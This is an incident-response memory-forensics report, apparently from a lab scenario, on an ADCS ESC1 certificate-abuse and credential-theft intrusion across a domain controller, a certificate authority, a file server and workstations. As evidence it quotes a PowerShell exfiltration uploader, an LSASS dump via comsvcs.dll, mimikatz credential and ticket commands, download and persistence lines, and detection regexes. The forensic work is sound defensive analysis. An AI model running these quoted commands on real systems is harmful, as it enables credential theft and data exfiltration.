## MF-17 — ca01 physical memory: ADCS CA abuse for `MizanVPNUser` (ESC1) + post-ex toolkit & onstart persistence

- **Summary:** ca01 (10.10.1.25), the ADCS CA, has resident in memory the attacker's certificate-abuse
  and post-exploitation tooling: `Rubeus.exe` / `Certify` / `mimikatz`, the vulnerable template
  **`MizanVPNUser`** with `adm.r.cruz@corp.mizanchain.com` as the requested UPN, LSASS-dump helpers
  (`comsvcs.dll`, `procdump`, `MiniDumpWriteDump`), `ntdsutil.exe`, `bitsadmin`/`certutil` download &
  decode, `rclone` staging, and an `schtasks /create /sc onstart` persistence line. An Azure RunCommand
  "command finished" record (`RunCommand_34`, 2026-12-06T23:11:22Z) is also present.
- **Severity:** High · **Confidence:** **corroborated** (volatile-memory strings; the CA/template context
  independently established by dc01 MF-16 and wire NF-07)
- **Affected assets:** ca01 (CA), corp.mizanchain.com domain, `MizanVPNUser` template.
- **Source file / ref:** `Memory Dumps/ca01-PhysicalMemory.raw` (20,398,997,504 B; padded read-only).
- **Evidence:** `supporting/ca01_mem_strings_ascii.txt`, `supporting/ca01_mem_strings_utf16.txt`.
  Notable verbatim strings (values not reproduced):
  `MizanVPNUser`, `CN=adm.r.cruz`, `adm.r.cruz@corp.mizanchain.com`, `Dupn=adm.r.cruz@…`,
  `Principal Name=adm.r.cruz@corp.mizanchain.com`, `C:\Temp\Rubeus.exe`, `mimikatz`, `comsvcs.dll`,
  `procdump`, `MiniDumpWriteDump`, `ntdsutil.exe`, `bitsadmin /transfer`, `certutil -dsT`,
  `schtasks /create /sc onstart /tn …`, `rclone`.
- **Analysis:** AD CS is the **T1649** leg of the chain: the dc01 markers (MF-16) show the ESC1 request
  succeeded against `MizanChain-Root-CA\MizanVPNUser`; ca01 memory carries the same toolkit + template
  name, consistent with the CA being the issuing host the tooling was run against/near. `mimikatz`
  (sekurlsa), `comsvcs.dll`/procdump and `ntdsutil.exe` indicate LSASS/NTDS credential-harvest tooling
  staged on the CA; `schtasks /sc onstart` is persistence.
- **Corroboration:** MF-16 (dc01 ESC1/PKINIT/`ntds.dit`), MF-14 (ws01 tooling strings), wire **NF-07**,
  disk DF-21 (web01 tool delivery of Certify/Rubeus/mk.exe).
- **Alternative explanations:** several strings are generic Windows/EDR material — the `(?i)(?:…cat|tac|
  xxd|…|curl|wget|…)` and `(ipconfig|curl|ping|wget|bitsadmin|certutil|schtasks|mshta|rundll32|…)` regexes
  are **defensive detection rules**, and `velociraptor-client.agenticir.si` is **lab IR tooling** — all
  excluded from the IOC set. The credential/LSASS tooling and the `MizanVPNUser`/`adm.r.cruz` markers are
  not explained by lab activity → **inference-level** attribution.
- **Assessment:** ca01 independently confirms the ADCS ESC1 tooling footprint; complements the dc01
  DA/PKINIT markers. **MITRE:** T1649, T1003.001, T1003.003, T1059.005, T1053.005, T1105.
- **Recommendations:** Revoke any `MizanVPNUser`-issued certs and the `adm.r.cruz` PKINIT identity; fix the
  template (enrollee-supplied-subject / no client-auth on low-priv templates); remove the onstart task;
  rotate KRBTGT/DA creds.
- **References:** `supporting/ca01_mem_strings_*.txt`.

## MF-18 — fs01 memory: Treasury file-share access as `adm.r.cruz`, cluster secrets/etcd keys, and post-ex tooling

- **Summary:** fs01 (10.10.1.15), the Treasury/Settlements file server, has resident in memory the
  **`MIZAN\adm.r.cruz`** interactive session traversing `\\fs01\Treasury` (`C:\CorpData\Treasury\
  DecemberSettlements-2026\{Settlements,Exceptions}`), **k3s/etcd keyspace** strings
  (`/registry/pods|jobs|events/payments/settlement-engine…`, `/registry/leases/kube-system/*`),
  post-exploitation tooling strings (`invoke-mimikatz`, `sekurlsa`, `procdump`, `MiniDumpWriteDump`,
  `certutil -decode`, `bitsadmin /transfer`, `schtasks /sc onstart`, `rclone`), and a WMI host-recon /
  log-clear command list. Exfiltrated **KYC/settlement customer records** and the settlement CSV set are
  also present.
- **Severity:** High · **Confidence:** **corroborated** (volatile-memory strings; account/share context
  independently established by MF-12, prior F12 and the wire/disk evidence)
- **Affected assets:** fs01 (file server), `\\fs01\Treasury`, `adm.r.cruz`, `svc_settle`, corp treasury data.
- **Source file / ref:** `Memory Dumps/fs01-PhysicalMemory.raw` (20,397,948,928 B; padded read-only).
- **Evidence:** `supporting/fs01_mem_strings_ascii.txt`, `supporting/fs01_mem_strings_utf16.txt`.
  Notable (values not reproduced):
  `MIZAN\adm.r.cruz`, `USERNAME=adm.r.cruz`, `<Data Name="SubjectUserName">adm.r.cruz</Data>`,
  `\\*\Treasury`, `\??\C:\CorpData\Treasury`, `...\DecemberSettlements-2026\Settlements`,
  `...\Exceptions\Exception_Review_Memo.docx`, `Settlements\SETTLE-20261205-*.csv`,
  `Settlements\settlement_batch_2026-11-27.csv`, `\registry\pods\payments\settlement-engine-29941395-glvqn`,
  `\registry\leases\kube-system\k3s-etcd`, `invoke-mimikatz`, `sekurlsa`, `procdump.exe`,
  `MiniDumpWriteDump`, `certutil -decode`, `bitsadmin /transfer`, `schtasks /create /sc onstart`, `rclone`.
- **Analysis:** The `adm.r.cruz` session on the Treasury share is the **business-objective** leg: the
  attacker reaches the settlement data as the compromised admin (matches MF-12's `\\fs01\Treasury\
  Settlements` note and the `svc_settle` service account). The **k3s/etcd keys** (`/registry/...`) in
  fs01 memory indicate the cluster's datastore content (pods/jobs/events/leases, incl.
  `settlement-engine-*` objects) was present on the file server — consistent with the etcd dump the
  attacker handled. The post-ex strings and the WMI recon/log-clear list are the standard cleanup/
  collection set seen on the other hosts.
- **Corroboration:** MF-12 (fs01 settlement share + `svc_settle`), prior **F12**; web01 DF-22/DF-23
  (KYC/settlement exfil set); k8s01 DF-33 (`settlement-engine` secret dumper); wire NF (SMB/egress).
- **Alternative explanations:** some strings are **lab/EDR material** — `velociraptor-client.agenticir.si`
  (lab IR), Elastic-Agent (`otelcol`) JSON logs, the `(ipconfig|curl|…|bitsadmin|certutil|schtasks|…)`
  regex and the `|svchost.exe|explorer.exe|…` process list are **defensive signatures / Windows noise**;
  the Treasury-mismatch text is the scenario's **fictional** business note. These are excluded from the
  IOC set. The `adm.r.cruz`/share/etcd content is **not** explained by lab activity → inference-level
  attribution.
- **Assessment:** Independently confirms fs01 as the Treasury **data target** (reached as the compromised
  admin) and the presence of cluster/datastore and customer-record data on the file server.
  **MITRE:** T1083, T1039, T1003 (tooling), T1562.001 (log-clear intent), T1074.
- **Recommendations:** Treat `\\fs01\Treasury` (settlements/KYC) as exfiltrated; rotate `adm.r.cruz`,
  `svc_settle` and the k3s/etcd encryption material; audit fs01 share access and the settlement files.
- **References:** `supporting/fs01_mem_strings_ascii.txt`, `supporting/fs01_mem_strings_utf16.txt`.

## MF-19 — Workstation fleet (ws02–ws07): collector uploader + mimikatz/LSASS-dump activity (ws02 with exact timestamps)

- **Summary:** Windows memory across the workstations **ws02–ws07** carries the attacker's **collection
  uploader** (the same `put.ASHX` drop client seen on ws01) and **mimikatz / LSASS-dump** activity. On
  **ws02** a resident **Windows Defender engine log** dates the mimikatz runs precisely
  (2026-12-06 **22:09–22:12Z** `sekurlsa::logonpasswords` & `sekurlsa::tickets /export`; **22:13–23:25Z**
  `rundll32 … comsvcs.dll MiniDump <pid> C:\Temp\loot\ws02\mimi\lsass.dmp full`).
- **Severity:** High · **Confidence:** **directly-observed** for the ws02 timestamped engine log;
  **corroborated** for the fleet-wide collector/mimikatz strings (independently supported by the web01
  IIS logs and the exfil drop) · **Affected assets:** ws02–ws07, web01 (drop)
- **Source files:** `Memory Dumps/ws0{2..7}-PhysicalMemory.raw` (padded read-only); evidence
  `supporting/ws0{2..7}_mem_strings_ascii.txt`, `supporting/ws0{2..7}_mem_strings_utf16.txt`.
- **Evidence (verbatim, values redacted):**
  - **ws02** Defender engine log (repeated):
    `2026-12-06T22:09:19.012 Engine:command line reported as threat: C:\Temp\mk2.exe(… privilege::debug sekurlsa::logonpasswords exit)`
    … `2026-12-06T22:11:19.597 … sekurlsa::tickets /export` ;
    `2026-12-06T22:13:36.678 … rundll32.exe … comsvcs.dll MiniDump 968 C:\Temp\loot\ws02\mimi\lsass.dmp full`
    (also 22:28Z, 23:16–23:25Z).
  - **ws02** collector + mimi staging: `$wc=New-Object Net.WebClient; $wc.UploadFile('http://10.10.1.20/uploads/kyc/CUS-777777/put.ASHX?p=…'+$n,$t)`;
    `$p="C:\Temp\mk_$tag$i.exe"; Copy-Item C:\Temp\mk.exe $p -Force` (mimikatz rename loop);
    upload names `i230_ws02__…`/`i240_ws02__…` (incl. DPAPI `Protect\S-1-5-21-…` master-key + OneDrive settings).
  - **ws04 / ws05**: resident `CommandLine= … $wc.UploadFile('http://10.10.1.20/uploads/kyc/CUS-777777/put.ASHX?p=C:\inetpub\mizanpay\uploads\kyc\CUS-777777\'+$n,$t) | Out-Null; "UP …"`.
  - **ws03 / ws04 / ws05 / ws06**: `mimikatz.exe "sekurlsa::minidump…`, `sekurlsa::credman`,
    `sekurlsa::logonpasswords`.
  - **ws07**: `…mimikatz_kirbi_ticket…` (ticket export), `certutil -urlcache`, `bitsadmin /transfer`.
- **Analysis:** ws02's Defender engine log is the **strongest** artefact: it is a host-generated,
  millisecond-timestamped record that the mimikatz binary (`C:\Temp\mk2.exe`) was **executed** with
  `sekurlsa::logonpasswords`, `sekurlsa::tickets /export`, and that **LSASS was dumped via
  `comsvcs.dll MiniDump`** to `C:\Temp\loot\ws02\mimi\lsass.dmp`. The uploaded `i230_ws02…`/`i240_ws02…
  mimi/cloudap/lg2/logon/tickets` items (web01 drop, DF-22) are the **outputs** of exactly this activity.
  The `put.ASHX` uploader on ws02/ws04/ws05 is the **same** collector found on ws01 (MF-14a).
- **Corroboration:** ws01 (MF-14a/14c), web01 DF-22 (drop contents incl. `i230_mimi`, `i240_ws02`) and
  DF-25 (IIS logs: ws01–ws07 blank-UA `put.ASHX` uploads); `comsvcs.dll MiniDump` also appears on
  ca01/fs01 memory (MF-17/MF-18).
- **Alternative explanations (anti-misattribution — important):** ws02–ws07 memory also holds a **large
  volume of generic malware / AV-signature strings** with **non-ARTEX** endpoints — e.g.
  `92.63.197.60/vnc.exe`, `52.41.122.38` (Meterpreter/`Invoke-Shellcode`), `mindfree.co.za`, `landing.yetiapp.ec`,
  `scaladevelopments.scaladevco.com`, `cdn.discordapp…`, `docs.healthmade.org`, `bitsadmin /addfile adobe_upd`,
  plus YARA-style labels (`HKTL_mikatz_*`, `Behavior:Win32/OfficeTemplateInjc`, `appinitglobalhooks-mimikatz-master`,
  `Lua:PeOriginalName!rclone`). These are **Defender definitions / a malware corpus**, not the ARTEX chain
  (ARTEX used web shells + RunCommand + `37.27.52.19`), and are **excluded** from the IOC set. `rclone`
  appears largely as PE metadata/agent material; attacker rclone execution on the workstations is **not**
  asserted from these strings alone.
- **Assessment:** Extends the fleet picture from ws01 to the other workstations: the attacker ran
  mimikatz/LSASS dumping and the `put.ASHX` collector across the fleet. **MITRE:** T1003.001, T1003.002,
  T1555, T1558, T1041, T1059.001.
- **Recommendations:** Treat all seven workstations' credential material (LSASS/DPAPI/browser) as
  compromised; rotate user credentials; hunt the `C:\Temp\mk*.exe` / `C:\Temp\loot\*\mimi\lsass.dmp`
  paths and the `put.ASHX` upload pattern.
- **References:** `supporting/ws0{2..7}_mem_strings_ascii.txt`, `supporting/ws0{2..7}_mem_strings_utf16.txt`;
  `../disk_forensics/findings.md` DF-22/DF-25.

## MF-20 — Consistency with prior findings (agreements / contradictions)

- **Corroborated:** poisoned `settlement-engine` workload with bank creds (MF-06 ↔ prior triage);
  `svc_settle`/`\\fs01\Treasury\Settlements` (MF-12 ↔ prior ELK); attacker origin `37.27.52.19` (MF-02).
- **Not contradicted — remains CONTRADICTED in prior work:** the `cloudadmin` ROPC credential-theft
  claim. No `cloudadmin` ROPC credential material was recovered from memory that would revive it;
  memory neither confirms nor refutes beyond the existing `50126` evidence. **unconfirmed** here.
- **Refined by this phase (new, not prior):** the blanket prior statement that "DCSync failed" is
  **host-scoped**. Remote DCSync from web01/ca01 failed (RPC 1825), but dc01 memory shows the SYSTEM
  RunCommand execution context in which the *local* DCSync succeeded (MF-21 ↔ disk DF-48). Recorded as
  D-09 in `../correlation/disagreements.md`.
- **New DC-side corroboration:** dc01 memory independently dates the credential-collection window
  (`VSSVC.exe` 20:25:03–20:34:16Z) that produced `C:\Temp\artx` (disk DF-46) and keeps the
  `script51.ps1` hybrid-identity probe alive at capture (disk DF-49).

## Technical decisions

| Decision | Rationale |
|---|---|
| Streamed/targeted carve instead of full heap parse for 11.5 GB k3s blob | RAM/time bounds |
| Reconstruct attacker scripts from memory-resident `echo${IFS}<b64>` chunks | Only in-memory copy available |
| `dmsetup` read-only padded view for Windows images | Images are 3 MiB shorter than nominal RAM (see `evidence_inventory.md`) |
| Redact all credential values; record presence/location only | Mission constraint |

## Issues encountered

| Issue | Resolution |
|---|---|
| Volatility rejected DTB (`Max pointer … > FileLayer.maximum_address`) | Read-only `losetup`+`dmsetup` padded view (3 MiB zero tail) |
| Symbol download from MSDL blocked in-plugin | Manual `urllib` fetch of `ntkrnlmp.pdb`, local `pdbconv` → ISF |
| `hashdump`/`lsadump`/`yarascan` unavailable (`Crypto`/`yara` absent) | Documented in `limitations.md`; substitute string sweeps |
| A lab SMB password appeared in a generated context file | Redacted across the category; leak-scan clean |

## MF-21 — dc01 process memory: SYSTEM RunCommand→cmd→PowerShell chain live at capture; VSS window matches the `ntdsutil` IFM

- **Summary:** Volatility's structural plugins on dc01 show the **Azure RunCommand extension running a
  PowerShell script as `NT AUTHORITY\SYSTEM` at the moment of capture**
  (`RunCommandExtension.exe → cmd.exe → powershell -ExecutionPolicy Unrestricted -File script51.ps1`,
  all created 2026-12-06T22:26:47Z and still resident at the 2026-12-07T04:24Z capture). The same image
  dates `VSSVC.exe` to **20:25:03–20:34:16Z**, exactly the interval in which the disk shows the
  `ntdsutil` IFM + hive/LSASS collection (`C:\Temp\artx`, DF-46). No attacker service is registered.
- **Severity:** High · **Confidence:** **directly-observed** (Volatility `pslist`/`pstree`/`cmdline`/
  `svcscan`) · **Affected assets:** dc01
- **Source files:** `Memory Dumps/dc01-PhysicalMemory.raw` (read-only padded `dmemdc01`); evidence
  `supporting/win_dc01_pslist.txt`, `win_dc01_pstree.txt`, `win_dc01_cmdline.txt`,
  `win_dc01_svcscan.txt`, `win_dc01_malfind.txt`, `win_dc01_netscan.txt`.
- **Evidence:**
  - `pslist` (create times UTC): `3352 cmd.exe 22:26:47` ← `2612 cmd.exe 22:26:47` ←
    `7692 RunCommandExte 22:26:47` ← `2436 cmd.exe 22:26:47` ← `10200 powershell.exe 22:26:47`.
  - `cmdline`: `cmd /C C:\Packages\Plugins\Microsoft.CPlat.Core.RunCommandWindows\1.1.23\bin\
    RunCommandExtension.exe "enable"`; `"cmd" /Cpowershell -ExecutionPolicy Unrestricted -File
    script51.ps1`; `powershell -ExecutionPolicy Unrestricted -File script51.ps1`.
  - `svcscan`: `VSS` = `SERVICE_DEMAND_START` / `SERVICE_STOPPED`; no service binary outside
    `%systemroot%`; no attacker service.
  - `pslist`: `9704 VSSVC.exe` start 2026-12-06T20:25:03Z, exit 20:34:16Z.
  - `netscan` produced **no rows** (header only) — recorded as a limitation.
  - `malfind` returned RWX `VadS` regions in **9 processes**: `MicrosoftDnsAg` (377 rows — managed-code
    JIT, benign), `MsMpEng.exe` (11), `powershell.exe` (**3**, `PAGE_EXECUTE_READWRITE`), `RunCommandExte`
    (**2**), `WaAppAgent`, `taskhostw`, `ServerManager`, `Microsoft.Acti`, `WindowsAzureGu`. The
    PowerShell/RunCommand hits match the live cloud-execution chain (below); no unknown process held
    RWX private memory.
- **Analysis:** The live `script51.ps1` is the hybrid-identity probe recovered from disk (DF-49): it
  imports the AD module and attempts `AZUREADSSOACC$`/`AADInternals`. Its continued residency six hours
  after launch (blocked on `Install-Module`/SSPI) independently confirms the disk finding that the
  attempt had **not completed**. The VSS window is the only plausible source of the 20:25Z shadow
  snapshots that the `ntdsutil` IFM transcript reports as unmounted.
- **Corroboration:** `../disk_forensics/findings.md` DF-46 (IFM/hives/LSASS, 20:25Z), DF-49
  (`script51.ps1`), DF-50 (no persistence); MF-16 (dc01 strings).
- **Alternative explanations:** A `script51.ps1` file also existed during the 2026-12-06 02:53Z lab run
  (sequence reuse), but the *process start time* (22:26:47Z) and the live AD/`AADInternals` script
  content tie this instance to the attack window, not the lab baseline. The `malfind` RWX regions in
  `MicrosoftDnsAg` are consistent with .NET/JIT memory and are **not** treated as injected code.
- **Assessment:** Adds the process-level execution context for the DC: **cloud RunCommand as SYSTEM**,
  still running at capture, and time-binds the credential-collection burst to a VSS/IFM operation.
  **MITRE:** T1059.001, T1059.003, T1078.002, T1003.003.
- **Recommendations:** Kill/inspect leftover `RunCommandExtension` sessions; disable or tightly scope
  the RunCommand extension and its SP; alert on `ntdsutil`+VSS on DCs.
- **References:** `../disk_forensics/findings.md` DF-46/DF-49/DF-50.

## MF-22 — fs01 process memory: RDP session 2 (`adm.r.cruz`), Provisioning-Agent restart at 23:02:47Z, no attacker process or persistence

- **Summary:** Volatility's structural plugins on fs01 (build 26100, 2 vCPU, captured **2026-12-07T04:24:05Z**)
  show (a) an **interactive RDP session (session 2)** created at **20:39:17Z** for `adm.r.cruz`,
  (b) the **`AADConnectProvisioningAgent.exe` (PID 9984)** service process re-created at
  **2026-12-06T23:02:47Z** — the same instant the System log records the service restart during the
  attacker playbook, (c) `Microsoft.ECMA2Host.Service.exe` (PID 3596) from baseline boot (18:09:14Z),
  and (d) **no attacker process, injected region, service or network artefact**; `netscan` is empty
  (header only).
- **Severity:** Medium (context/negative) · **Confidence:** **directly-observed** (Volatility
  `pslist`/`pstree`/`cmdline`/`svcscan`) · **Affected assets:** fs01, `adm.r.cruz`
- **Source files:** `Memory Dumps/fs01-PhysicalMemory.raw` (read-only padded `memfs01`); evidence
  `supporting/win_fs01_windows_{info,pslist,pstree,cmdline,netscan,svcscan}.txt`.
- **Evidence:**
  - `info`: `Major/Minor 15.26100`, `KeNumberProcessors 2`, `SystemTime 2026-12-07 04:24:05Z`, 149 procs.
  - `pslist` **session 2** (SessionId = 2): `6380 winlogon.exe 20:39:17` ← `2508` (TermService svchost);
    `5604 rdpclip.exe 20:39:20`; `7464 userinit.exe 20:39:22`; `8164 explorer.exe 20:39:22`;
    `6300 ServerManager 20:39:27`; `9508 LogonUI.exe 20:49:40` (= session lock).
  - `pslist`: `9984 AADConnectProv 23:02:47` (PPID 912 = `services.exe`), matching System `7036`
    start at 23:02:50Z / stop 23:02:47Z (DF-53); `3596 Microsoft.ECMA 18:09:14` (baseline);
    `3708 sshd.exe`, `3904 MsMpEng.exe`, `3700 WaAppAgent.exe` all at 18:09:14Z (baseline).
  - `cmdline`: `Microsoft.ECMA2Host.Service.exe` and `AADConnectProvisioningAgent.exe` full service
    command lines; no RunCommand/powershell process resident at capture.
  - `svcscan`: 1,420 service records; no binary path under `\Temp\`, `\Users\`, `artx`, `i267`, or any
    non-`%systemroot%` location.
  - `netscan`: **no rows** (header only) — recorded as a limitation (same as dc01, MF-21).
  - `malfind`: no unknown process held RWX private memory (see `../quality_review.md`).
- **Analysis:** The 20:39:17Z session-2 process cluster is the memory-side image of the inbound RDP
  from `10.10.2.10` (ws01) recorded in the TS logs (DF-56); `LogonUI` at 20:49:40Z is the lock seen in
  the RDP disconnect. The Provisioning-Agent re-spawn at 23:02:47Z places the hybrid-identity service
  control (DF-53) *inside* the operator's playbook at the exact System-log timestamp, independently of
  disk. The absence of any RunCommand/powershell process at 04:24Z shows the playbook had ended before
  capture (its last status was 00:00:49Z).
- **Corroboration:** `../disk_forensics/findings.md` DF-53 (agent restart), DF-56 (RDP session),
  DF-57 (no persistence); System `7036`; TS `*.evtx`; ws01 memory (MT-21).
- **Alternative explanations:** the agent restart could be a legitimate service-recovery, but its exact
  coincidence with the attack playbook and the surrounding hostile commands (DF-53) make coincidence
  implausible; the `ECMA2Host` service is pre-installed baseline (18:09:14Z), not attacker-created.
- **Assessment:** Provides the **process-level, independent** timestamps for the two fs01 pivots
  (interactive RDP session and hybrid-identity agent control) and confirms **no resident attacker
  process or injected code**. **MITRE:** T1021.001, T1078.002, T1569 (not observed).
- **Recommendations:** correlate `adm.r.cruz` session-2 activity with the share harvest; treat the
  Provisioning Agent host as compromised; keep the `netscan` limitation on record.
- **References:** `../disk_forensics/findings.md` DF-53/DF-56/DF-57; `timeline.md` MT-35…MT-37.

